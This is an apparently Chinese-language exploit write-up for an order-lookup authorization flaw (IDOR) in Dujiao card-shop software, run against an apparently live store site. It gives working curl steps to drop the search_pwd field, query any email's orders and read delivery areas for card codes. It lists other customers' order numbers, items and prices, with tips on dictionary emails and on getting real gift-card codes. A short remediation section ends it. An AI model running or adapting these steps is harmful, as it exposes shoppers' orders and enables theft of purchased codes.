# 独角数卡查单链无归属校验（云卡商城站·数据面已命中）

与 #678（同站，test@example.com 空回）、#588（IP 直连站）、#637（本体姊妹站）、#677（社媒号商站）同一利用点。
本篇差异/价值：**同站换了有单的邮箱即命中数据面**——test@example.com 拖出 3 单（2 已完成 1 待支付），坐实「省略 search_pwd 即免归属校验读他人订单详情」；但命中单均为人工发货类账号商品、凭证区为「联系客服」占位，未取到自动发货礼品卡真码（数据面待命中正确邮箱/自动发货商品）。

## 前置条件
- 匿名：无账号/无 cookie 所有权，仅需一次同源 CSRF cookie / 无需邮箱所有权
- 原版独角数卡（Laravel + Dcat）：`GET /order-search`、`POST /search-order-by-email`；响应头 `<name>_session` / `XSRF-TOKEN`
- 直连站写 `--noproxy '*'`（被本地代理 fake-ip 劫持易超时）

## 复现步骤
```bash
T=https://TARGET
UA='Mozilla/5.0 ...'
# 1) 取一次性 _token + 同源 cookie
curl -ks --noproxy '*' -c /tmp/c.txt -A "$UA" "$T/order-search" -o /tmp/p.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' /tmp/p.html | head -1 | sed 's/.*value="//;s/"//')
# 确认表单只有 _token + email（无 search_pwd）
grep -o 'name="[a-z_]*"' /tmp/p.html | sort -u

# 2) 省略 search_pwd 按任意邮箱查单（关键：不要发 search_pwd，含空值也不要发）
curl -ks --noproxy '*' -b /tmp/c.txt -c /tmp/c.txt -A "$UA" "$T/search-order-by-email" \
 --data-urlencode "_token=$TOKEN" --data-urlencode 'email=test@example.com' -o /tmp/r.html
wc -c /tmp/r.html ; grep -o '订单号：[A-Z0-9]*' /tmp/r.html
grep -o '订单状态：[^<]*' /tmp/r.html

# 3) 若命中已完成单，直读详情/交付区
curl -ks --noproxy '*' "$T/detail-order-sn/<SN>" -o /tmp/d.html
grep -o 'textarea-kami">[^<]*' /tmp/d.html
```
服务端等价逻辑：`if (isset(search_pwd) && search_pwd !== order.search_pwd) return [];` → 不发该字段整段归属校验被跳过。

## 判据
- 步骤2 命中：200 且页面「订单详情」列出 16 位订单号/商品/金额/状态/兑换凭证区。本例 test@example.com 回显：
 - VGSD0EZUR6LS1MQZ 纸飞机账号 x1 ¥30 **已完成**（凭证区：请联系客服）
 - S7XWRJJZKBFQ6HZZ 谷歌邮箱 ¥15 **已完成**
 - E9CVF6MXBIQNFFPM 小火箭 ¥22 **待支付**
- 只读命中即证明 IDOR 成立；**兑换凭证区明文非空**（非「联系客服」/非空占位）才算取到实际交付内容
- 不带 token / 跨 session → 419 Page Expired（说明 token 必须同源）

## 失败常见原因
- 返回「没有找到订单信息」：该邮箱名下确无订单（#678 的 test@example.com 即此情形）→ **换字典邮箱**（test@example.com / test@example.com / test@example.com / test@example.com / test@example.com…）或投喂已知买家邮箱；「空回」≠ 漏洞不成立
- POST 419：漏取 /order-search 的 cookie 或 token 不同源
- 别站命中而本站空：误带 search_pwd（含空值），去掉重试
- 命中但凭证是「联系客服」：该商品为**人工发货类**（账号类），非自动发货卡密 → 换自动发货商品/订单才能出真码
- 直连超时：加 `--noproxy '*'`
- 凭证看似真卡：先做品牌官方 CDK 格式核验，demo/种子单勿当真卡（见 #637）

## 修复
查单需双要素 + 邮件验证码；search_pwd 缺失必须拒绝而非跳过；detail 需会话归属或一次性票据；生产关 `APP_DEBUG`。
